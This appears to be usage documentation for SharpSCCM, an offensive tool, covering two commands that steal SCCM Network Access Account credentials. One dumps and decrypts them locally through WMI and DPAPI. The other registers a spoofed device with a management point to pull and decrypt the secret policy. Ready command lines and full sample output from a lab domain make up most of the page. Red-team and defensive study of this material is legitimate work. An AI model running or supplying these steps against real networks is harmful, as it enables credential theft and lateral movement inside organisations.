# local naa

### Description
Dump and decrypt Network Access Account (NAA) credentials from the local SCCM client machine

### Requirements
- High integrity (i.e., Administrator/SYSTEM) context on an SCCM client
- A Network Access Account(s) is configured for the site

### Example Usage

Dump NAA via WMI and decrypt with DPAPI master key

 &nbsp; &nbsp;`SharpSCCM.exe local naa wmi`

### Example Output
```
.\SharpSCCM.exe local naa wmi

  _______ _     _ _______  ______  _____  _______ _______ _______ _______
  |______ |_____| |_____| |_____/ |_____] |______ |       |       |  |  |
  ______| |     | |     | |    \_ |       ______| |______ |______ |  |  |

[*] Retrieving Network Access Account blobs via WMI

[+]     Connecting to \\localhost\root\ccm\policy\Machine\ActualConfig
[+]     Executing WQL query: SELECT * FROM CCM_NetworkAccessAccount

[*] Elevating to SYSTEM via token duplication for LSA secret retrieval
[*] RevertToSelf()

[*] Secret  : DPAPI_SYSTEM
[*]    full: <REDACTED>
[*]    m/u : <REDACTED>

[*] SYSTEM master key cache:

{340f2212-5765-4e57-8931-070fadb401c2}:<REDACTED>
{3c58124e-ef4e-4841-900c-3183550720b3}:<REDACTED>
{226f00ce-7ab9-4fff-a7e0-665e7afb2785}:<REDACTED>
{6641ae28-12b2-4e79-abe4-2199ac0245b1}:<REDACTED>


[*] Triaging Network Access Account Credentials

     Plaintext NAA Username         : APERTURE\networkaccess
     Plaintext NAA Password         : <REDACTED>
```

# get naa

### Description
Request the machine policy from a management point to obtain network access account credentials

### Requirements
- Low integrity context on an SCCM client
- Computer account credentials
- A Network Access Account(s) is configured for the site

### Example Usage

Get NAA by registering and automatically approving a new device, requesting machine policy via HTTP, and decoding/decrypting creds with key included in the response

 &nbsp; &nbsp;`SharpSCCM.exe get naa -u <computer$> -p <password>`

### Example Output
```
.\SharpSCCM.exe get naa -u chell$ -p <password>

  _______ _     _ _______  ______  _____  _______ _______ _______ _______
  |______ |_____| |_____| |_____/ |_____] |______ |       |       |  |  |
  ______| |     | |     | |    \_ |       ______| |______ |______ |  |  |

[+] Connecting to \\localhost\root\ccm
[+] Executing WQL query: SELECT Name,CurrentManagementPoint FROM SMS_Authority
[+] Current management point: atlas.aperture.sci
[+] Site code: PS1
[+] Created "ConfigMgr Client Messaging" certificate in memory for device registration and signing/encrypting subsequent messages
[+] Wrote "ConfigMgr Client Messaging" certificate to My store for CurrentUser
[+] Discovering local properties for client registration request
[+] Modifying client registration request properties:
      FQDN: CAVE-JOHNSON-PC.APERTURE
      NetBIOS name: CAVE-JOHNSON-PC
      Authenticating as: chell$
      Site code: PS1
[+] Sending HTTP registration request to atlas.aperture.sci:80
[+] Received unique GUID for new device: GUID:A7FC423E-FF62-48B1-8A42-9447178D16C5
[+] Obtaining Full Machine policy assignment from atlas.aperture.sci PS1
[+] Found 43 policy assignments
[+] Found policy containing secrets:
      ID: {096db290-7e52-41cb-839c-b8af87b82abf}
      Flags: RequiresAuth, Secret, IntranetOnly, PersistWholePolicy
      URL: http://<mp>/SMS_MP/.sms_pol?{096db290-7e52-41cb-839c-b8af87b82abf}.4_00
[+] Adding authentication headers to download request:
      ClientToken: GUID:A7FC423E-FF62-48B1-8A42-9447178D16C5;2022-10-17T23:24:00Z;2
      ClientTokenSignature: 9BAF8C2981B17DE0E056C42E8E4605B72A0559CE30C245E06CADC65A25A37D342595B6DCC542ABB9C20A01E9D1E71B1E8B52E8CF6B9C6214C76CA1C636B301031E15E8A53D1A2E52E18416F6A77F1BD8D793184995D93423E1F346E6B131CE07908DC26FB20CCF09F1B1FC2318104C7145B69D6870819CB9B35C8F87C3CB311211F84BA812EC15AAD7C3E512BF73D67A5AA7EA180E07E35E712CC69DF034183BA89C5937AC3EF954E5B3D8401172B6C0850695436180FD3A4185F4702F2647AE1E747BD5D64707123F003958CF110E7191CE5D299F97CCE4D01965F92496C748DD0F0A20CDB3F469C8BB5A33340142CD91B8F1C7D3082EC6B86080072783390A
[+] Received encoded response from server for policy {096db290-7e52-41cb-839c-b8af87b82abf}
[+] Successfully decoded and decrypted secret policy
[+] Deleted "CN=ConfigMgr Client Messaging" certificate from My store for CurrentUser
[+] Encrypted NAA username: 89130000...<REDACTED>...6C006F00
[+] Encrypted NAA password: 89130000...<REDACTED>...8D3C0000
[+] Done! Encrypted NAA hex strings can be decrypted offline using the "DeobfuscateNAAString.exe <string>" command

..\..\..\DeobfuscateNAAString\Release\DeobfuscateNAAString.exe 89130000...<REDACTED>...06C006F00
Plaintext: APERTURE\networkaccess

..\..\..\DeobfuscateNAAString\Release\DeobfuscateNAAString.exe 89130000...<REDACTED>...8D3C0000
Plaintext: <REDACTED>
```